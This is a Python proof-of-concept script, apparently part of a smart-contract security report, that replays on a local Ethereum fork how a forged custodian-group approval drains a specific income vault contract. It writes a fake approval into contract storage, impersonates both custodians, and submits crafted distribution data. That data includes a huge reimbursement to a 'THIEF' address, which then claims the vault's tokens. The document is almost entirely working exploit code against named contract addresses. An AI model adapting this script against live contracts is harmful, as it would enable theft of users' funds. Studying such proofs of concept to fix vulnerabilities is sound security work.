"""What a forged approval of the 2-of-2 group pays out of the income vault 0x2e47dccd.

    anvil --fork-url <archive node> --fork-block-number 26720000 --auto-impersonate --port 8613
    uv run --with eth-abi --with eth-utils --with pycryptodome python run.py

The approval is written straight into the approval contract's storage (approvedOperations, slot 5, and the contract it
is for, slot 4), which is what a forged group signature leaves there. The custodians' acknowledgements are sent as
transactions from their accounts, as whoever has their keys would."""
import json, time, urllib.request
from eth_abi import encode
from eth_utils import keccak
U = "http://127.0.0.1:8613"
DAO, REG = "0x4e677e6d523981d7c810a0af008dc4aeda64787c", "0x7c399e6c6dbfc361fd7f8e3eaf1fe1e70882cc5e"
VAULT, BTCY, USDC = "0x2e47dccdeb2b28dc7a2671db3fd2238a67c49cad", "0xf94e45d79384df125c8b33118188be9a754364c4", "0xa0b86991c6218b36c1d19d4a2e9eb0ce3606eb48"
CUST = ("0xba3d60883b35eb8836b38af0d4780833805bf5be", "0x200e2e1cefd40708a43fa4ec88d6c9c3fcbebc58")
THIEF = "0x" + "cc" * 20

def rpc(m, *p):
    q = urllib.request.Request(U, json.dumps({"jsonrpc": "2.0", "id": 1, "method": m, "params": p}).encode(), {"content-type": "application/json"})
    r = json.load(urllib.request.urlopen(q, timeout=110)); return r["result"] if "error" not in r else r["error"]
def cd(s, *a):
    t = s[s.index("(") + 1:-1]; return "0x" + (keccak(text=s)[:4] + encode(t.split(",") if t else [], a)).hex()
def send(f, to, data):
    rpc("anvil_setBalance", f, hex(10**18)); q = {"from": f, "to": to, "data": data, "gas": hex(5_000_000)}; e = rpc("eth_call", q, "latest")
    if isinstance(e, dict): return "REFUSED " + str(e.get("data"))[:10]
    h = rpc("eth_sendTransaction", q)
    while not (r := rpc("eth_getTransactionReceipt", h)): time.sleep(.2)
    return "ok" if r["status"] == "0x1" else "FAILED"
def bal(a): return int(rpc("eth_call", {"to": BTCY, "data": cd("balanceOf(address)", a)}, "latest"), 16)
w = lambda x: format(x if isinstance(x, int) else int(x, 16), "064x")

def distribution(day, income, debts):
    """(day, root, tokens, income per token and kind, price per token, reimbursements), as the vault's 0xa18a7cec takes it"""
    parts = [w(2) + w(BTCY) + w(USDC), w(2) + "".join(map(w, income)), w(2) + w(1) * 2, w(len(debts)) + "".join(w(x) for d in debts for x in d)]
    off, at = [], 6 * 32
    for p in parts: off.append(at); at += len(p) // 2
    return w(day) + "55" * 32 + "".join(map(w, off)) + "".join(parts)
def forge(s, acks):
    op = rpc("eth_call", {"to": VAULT, "data": "0x8e4e5881" + w(32) + s}, "latest"); k = bytes.fromhex(op[2:])
    slot = lambda i: "0x" + keccak(k + i.to_bytes(32, "big")).hex()
    rpc("anvil_setStorageAt", DAO, slot(5), "0x" + w(1)); rpc("anvil_setStorageAt", DAO, slot(4), "0x" + w(VAULT))
    if acks: print("   acknowledgements", [send(c, REG, "0xb49c4d26" + op[2:]) for c in CUST])
    return "0xa18a7cec" + w(64) + op[2:] + s

print("block", int(rpc("eth_blockNumber"), 16), "vault", bal(VAULT), "thief", bal(THIEF))
first, paid = 20797, 20803  # the first day not yet processed, and the first with income
for day in range(first, paid + 1):
    income = [190550000000 if day == paid else 0] + [0] * 7
    s = distribution(day, income, [[THIEF, int("77" * 32, 16), 10**30]] if day == first else [])
    if day == first: print("day", day, "group approval alone:", send(THIEF, VAULT, forge(s, False)))
    d = forge(s, True); print("day", day, "with both acknowledgements:", send(THIEF, VAULT, d), "| processDay:", send(THIEF, VAULT, cd("processDay(uint256)", 10)))
print("claimReimbursement by the thief:", send(THIEF, VAULT, cd("claimReimbursement(address)", BTCY)))
print("vault", bal(VAULT), "thief", bal(THIEF))
